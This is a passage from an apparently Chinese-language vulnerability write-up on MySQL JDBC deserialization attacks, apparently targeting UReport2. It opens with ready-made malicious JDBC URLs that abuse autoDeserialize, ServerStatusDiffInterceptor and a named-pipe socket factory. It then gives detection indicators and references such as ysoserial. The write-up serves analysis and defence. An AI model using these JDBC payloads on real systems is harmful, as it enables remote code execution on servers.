jdbc:mysql://xxx/test?useSSL=false&autoDeserialize=true&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=mysql&socketFactory=com.mysql.cj.core.io.NamedPipeSocketFactory&namedPipePath=output.pcap

# MySQL 8.x (≤8.0.19)
jdbc:mysql://xxx/test?&maxAllowedPacket=74996390&autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=mysql&socketFactory=com.mysql.cj.protocol.NamedPipeSocketFactory&namedPipePath=output.pcap
```

### C. 检测 IOC

```
# 网络层
- 应用服务器向非预期 IP 的 3306/3307 端口发起连接
- MySQL 协议握手中包含异常 server_version

# 文件层
- 服务器上出现异常的 .pcap 文件（包含 0xACED 序列化魔数）
- Web 可写目录中出现非预期的二进制文件

# 日志层
- JDBC URL 中包含 autoDeserialize=true
- JDBC URL 中包含 namedPipePath 参数
- 应用日志中出现 ClassNotFoundException（gadget 类加载失败）
- 应用日志中出现 InvalidClassException（序列化版本不匹配）
```

### D. 参考资料

- MySQL Connector/J 源码: `com.mysql.cj.jdbc.result.ResultSetImpl`
- CVE-2021-2471: MySQL JDBC Client 反序列化漏洞
- UReport2 GitHub: https://github.com/youseries/ureport
- ysoserial: https://github.com/frohoff/ysoserial
